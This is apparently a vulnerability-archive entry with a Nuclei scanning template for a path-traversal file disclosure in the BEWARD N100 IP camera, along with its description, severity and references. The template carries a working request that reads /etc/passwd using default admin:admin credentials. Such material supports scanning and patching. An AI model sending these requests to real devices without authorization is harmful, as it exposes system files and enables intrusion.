---
title: 'beward-ipcamera-disclosure: BEWARD N100 H.264 VGA IP Camera M2.1.6 - Arbitrary File Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: BEWARD N100 H.264 VGA IP Camera
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/beward-ipcamera-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/ZHUs9YJdom3-E7KS22iZz2XQ9RAK2qMu0YLEPPvVjE6pS_lYIwJYOiii7ARXq4kET-OQCF0ewZcE_CHBLZMWaof2yGZmqxouV3bHjor19agSQFY2ffcJANU4U5BAT1YzwBFjKN6zivqQEbbw
references:
- https://www.exploit-db.com/exploits/46320
- https://nvd.nist.gov/vuln/detail/CVE-2019-25246
- https://www.zeroscience.mk/advisories/ZSL-2019-5511.html
- https://www.vulncheck.com/advisories/beward-n-h-vga-ip-camera-m-authenticated-file-disclosure
- https://github.com/advisories/GHSA-mfqx-6pfv-xp5p
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/beward-ipcamera-disclosure.yaml
- https://s4e.io/tools/beward-n100-h264-vga-ip-camera-arbitrary-file-disclosure
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2019-5511.php
---

# beward-ipcamera-disclosure: BEWARD N100 H.264 VGA IP Camera M2.1.6 - Arbitrary File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZHUs9YJdom3-E7KS22iZz2XQ9RAK2qMu0YLEPPvVjE6pS_lYIwJYOiii7ARXq4kET-OQCF0ewZcE_CHBLZMWaof2yGZmqxouV3bHjor19agSQFY2ffcJANU4U5BAT1YzwBFjKN6zivqQEbbw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：BEWARD N100 H.264 VGA IP Camera
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The N100 compact color IP camera suffers from an authenticated file disclosure vulnerability. Input passed via the READ.filePath parameter in fileread script is not properly verified before being used to read files. This can be exploited to disclose the contents of arbitrary files via absolute path or via the SendCGICMD API.

## PoC

```yaml
id: beward-ipcamera-disclosure

info:
  name: BEWARD N100 H.264 VGA IP Camera M2.1.6 - Arbitrary File Disclosure
  author: geeknik
  severity: high
  description: The N100 compact color IP camera suffers from an authenticated file disclosure vulnerability. Input passed via the READ.filePath parameter in fileread script is not properly verified before being used to read files. This can be exploited to disclose the contents of arbitrary files via absolute path or via the SendCGICMD API.
  reference:
    - https://www.exploit-db.com/exploits/46320
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2019-5511.php
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 1
  tags: iot,camera,disclosure,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/operator/fileread?READ.filePath=/etc/passwd"

    headers:
      Authorization: "Basic YWRtaW46YWRtaW4="

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - 'root:[x*]:0:0:'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a551d5bd4c53f22f804fda72e67417377477507b5a2a7e3fedb7c170a203704202200a4ae7706c061c2963175f26598657441e6a7e8fce25be8b6f473f80039b3233:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_beward-ipcamera-disclosure-beward-n100-h-264-vga-ip-camera-m2-1-6-arbitrary-file-disclosur.yaml`](../../pocs/2025/2025_beward-ipcamera-disclosure-beward-n100-h-264-vga-ip-camera-m2-1-6-arbitrary-file-disclosur.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/beward-ipcamera-disclosure.yaml
- https://www.exploit-db.com/exploits/46320
- https://nvd.nist.gov/vuln/detail/CVE-2019-25246
- https://www.zeroscience.mk/advisories/ZSL-2019-5511.html
- https://www.vulncheck.com/advisories/beward-n-h-vga-ip-camera-m-authenticated-file-disclosure
- https://github.com/advisories/GHSA-mfqx-6pfv-xp5p
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/beward-ipcamera-disclosure.yaml
- https://s4e.io/tools/beward-n100-h264-vga-ip-camera-arbitrary-file-disclosure
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2019-5511.php
